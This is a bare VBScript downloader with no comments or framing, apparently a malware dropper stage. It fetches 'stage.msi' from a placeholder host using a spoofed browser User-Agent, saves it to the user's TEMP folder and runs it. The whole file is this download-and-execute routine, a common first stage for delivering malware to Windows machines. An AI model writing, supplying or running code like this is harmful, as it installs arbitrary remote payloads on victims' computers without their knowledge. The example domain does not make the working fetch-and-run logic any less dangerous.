retries = 0
w = 1
Set shell = CreateObject("WScript.Shell")
Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
http.Open "GET", "https://example.invalid/stage.msi", False
http.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
http.Send
If http.Status = 200 Then
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write http.ResponseBody
    stream.SaveToFile shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.msi", 2
    stream.Close
    shell.Run shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.msi", w, True
End If
